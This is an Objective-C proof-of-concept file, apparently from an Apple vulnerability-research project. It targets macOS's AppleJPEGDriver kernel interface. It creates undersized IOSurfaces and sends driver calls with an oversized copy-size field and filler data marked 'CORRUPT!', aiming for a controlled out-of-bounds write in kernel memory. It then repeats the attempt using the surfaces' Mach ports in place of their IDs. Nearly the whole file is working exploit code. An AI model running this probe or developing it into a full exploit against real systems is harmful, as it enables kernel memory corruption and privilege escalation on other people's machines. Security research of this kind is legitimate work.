/*
 * v047_iosurface_oob.m — Controlled OOB via real IOSurface ID
 *
 * From Ghidra RE: offset +0x30 in the input struct is an IOSurface ID.
 * The driver looks up this surface, maps its memory descriptor, and
 * uses it for buffer setup. By creating a small IOSurface and providing
 * a large value at +0x7C (copy size), we can cause the driver to
 * overflow the IOSurface-backed buffer with our controlled data.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -framework CoreFoundation -O2 -fobjc-arc \
 *         -o v047_iosurface_oob v047_iosurface_oob.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <mach/mach.h>

static int logfd = -1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

int main() {
    logfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-iosurface-oob.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 Controlled OOB via Real IOSurface ID ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* Step 1: Create IOSurfaces of various sizes.
     * The driver will use these for buffer setup.
     * Small surfaces → small internal buffers → OOB when +0x7C is larger. */

    logmsg("[Step 1] Creating IOSurfaces of various sizes...\n");

    struct {
        int width;
        int height;
        int bpe;
        const char *desc;
    } surf_configs[] = {
        {4,    4,   1, "4x4x1=16B"},
        {8,    8,   1, "8x8x1=64B"},
        {16,  16,   1, "16x16x1=256B"},
        {32,  32,   1, "32x32x1=1KB"},
        {64,  64,   1, "64x64x1=4KB"},
        {8,    8,   4, "8x8x4=256B"},
        {16,  16,   4, "16x16x4=1KB"},
        {32,  32,   4, "32x32x4=4KB"},
        {4,    4,   4, "4x4x4=64B"},
        {2,    2,   1, "2x2x1=4B"},
    };
    int nconfigs = sizeof(surf_configs) / sizeof(surf_configs[0]);

    IOSurfaceRef surfaces[10];
    uint32_t surf_ids[10];

    for (int i = 0; i < nconfigs; i++) {
        NSDictionary *props = @{
            (id)kIOSurfaceWidth: @(surf_configs[i].width),
            (id)kIOSurfaceHeight: @(surf_configs[i].height),
            (id)kIOSurfaceBytesPerElement: @(surf_configs[i].bpe),
            (id)kIOSurfacePixelFormat: @0x42475241,
        };
        surfaces[i] = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (!surfaces[i]) {
            logmsg("  [%d] FAIL: IOSurfaceCreate\n", i);
            continue;
        }
        surf_ids[i] = IOSurfaceGetID(surfaces[i]);
        size_t alloc = IOSurfaceGetAllocSize(surfaces[i]);
        logmsg("  [%d] %s → ID=%u alloc=%zu\n",
               i, surf_configs[i].desc, surf_ids[i], alloc);
    }

    /* Step 2: Open AppleJPEGDriver */
    logmsg("\n[Step 2] Opening AppleJPEGDriver...\n");

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { logmsg("[FAIL] service not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) { logmsg("[FAIL] open: 0x%x\n", kr); return 1; }
    logmsg("[+] AppleJPEGDriver opened\n");

    /* Step 3: Try each IOSurface ID with various +0x7C values.
     *
     * For each surface, we set:
     *   +0x30 = IOSurface ID (real, valid)
     *   +0x7C = various values (controls vector::resize + memmove size)
     *   +0x84 = "CORRUPT!" pattern
     *
     * If the driver allocates based on the surface size but copies
     * based on +0x7C, the mismatch causes OOB. */

    logmsg("\n[Step 3] Testing IOSurface ID + size combinations...\n");

    uint8_t input[4096];
    uint8_t output[4096];

    /* Values for +0x7C to try — these control copy size */
    uint32_t copy_sizes[] = {
        0x10, 0x40, 0x100, 0x400, 0x800,
        0x1000, 0x1800, 0x2000, 0x3000
    };
    int ncopies = sizeof(copy_sizes) / sizeof(copy_sizes[0]);

    for (int si = 0; si < nconfigs; si++) {
        if (!surfaces[si]) continue;

        for (int ci = 0; ci < ncopies; ci++) {
            memset(input, 0, sizeof(input));

            /* Validation fields */
            *(uint32_t *)(input + 0x04) = 0x200;
            *(uint32_t *)(input + 0x0c) = 0x10;
            *(uint32_t *)(input + 0x14) = surf_configs[si].width;
            *(uint32_t *)(input + 0x18) = surf_configs[si].height;
            *(uint32_t *)(input + 0x1c) = 0;

            /* IOSurface ID — the real surface */
            *(uint32_t *)(input + 0x30) = surf_ids[si];

            /* Copy size — may be larger than surface buffer */
            *(uint32_t *)(input + 0x7C) = copy_sizes[ci];

            /* Data region — attacker-controlled content */
            for (int j = 0x84; j < 4096 - 7; j += 8)
                memcpy(input + j, "CORRUPT!", 8);

            /* Log before call */
            {
                char line[256];
                int len = snprintf(line, sizeof(line),
                    "surf=%d(%s) id=%u copy=0x%x\n",
                    si, surf_configs[si].desc, surf_ids[si], copy_sizes[ci]);
                if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
            }

            size_t outsz = sizeof(output);

            /* Try both sel 4 (decoder) and sel 5 (encoder) */
            for (int sel = 4; sel <= 5; sel++) {
                kr = IOConnectCallStructMethod(conn, sel, input, sizeof(input),
                                               output, &outsz);

                if (kr == 0) {
                    logmsg("  *** SUCCESS: surf=%d sel=%d copy=0x%x ***\n",
                           si, sel, copy_sizes[ci]);
                }
            }

            if ((si == 0 && ci == 0) || ci == ncopies - 1)
                logmsg("  surf[%d] copy=0x%04x: 0x%08x\n",
                       si, copy_sizes[ci], kr);
        }
    }

    logmsg("\n[Step 4] Trying with IOSurface port instead of ID...\n");

    /* The +0x30 field might be a Mach port name, not an IOSurface ID.
     * Try sending the IOSurface's Mach port. */
    for (int si = 0; si < 3; si++) {
        if (!surfaces[si]) continue;

        mach_port_t port = IOSurfaceCreateMachPort(surfaces[si]);
        if (port == MACH_PORT_NULL) {
            logmsg("  [%d] no mach port\n", si);
            continue;
        }
        logmsg("  surf[%d] mach port = 0x%x\n", si, port);

        for (int ci = 0; ci < ncopies; ci++) {
            memset(input, 0, sizeof(input));
            *(uint32_t *)(input + 0x04) = 0x200;
            *(uint32_t *)(input + 0x0c) = 0x10;
            *(uint32_t *)(input + 0x14) = surf_configs[si].width;
            *(uint32_t *)(input + 0x18) = surf_configs[si].height;
            *(uint32_t *)(input + 0x1c) = 0;
            *(uint32_t *)(input + 0x30) = port;  /* Mach port instead of ID */
            *(uint32_t *)(input + 0x7C) = copy_sizes[ci];
            for (int j = 0x84; j < 4096 - 7; j += 8)
                memcpy(input + j, "CORRUPT!", 8);

            {
                char line[128];
                int len = snprintf(line, sizeof(line),
                    "port surf=%d port=0x%x copy=0x%x\n", si, port, copy_sizes[ci]);
                if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
            }

            size_t outsz = sizeof(output);
            kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                           output, &outsz);

            if (kr == 0)
                logmsg("  *** PORT SUCCESS: surf=%d port=0x%x copy=0x%x ***\n",
                       si, port, copy_sizes[ci]);
        }
        logmsg("  surf[%d] port tests done: last kr=0x%08x\n", si, kr);
    }

    logmsg("\n[*] All combinations tested.\n");

    IOServiceClose(conn);
    for (int i = 0; i < nconfigs; i++)
        if (surfaces[i]) CFRelease(surfaces[i]);
    close(logfd);
    return 0;
}
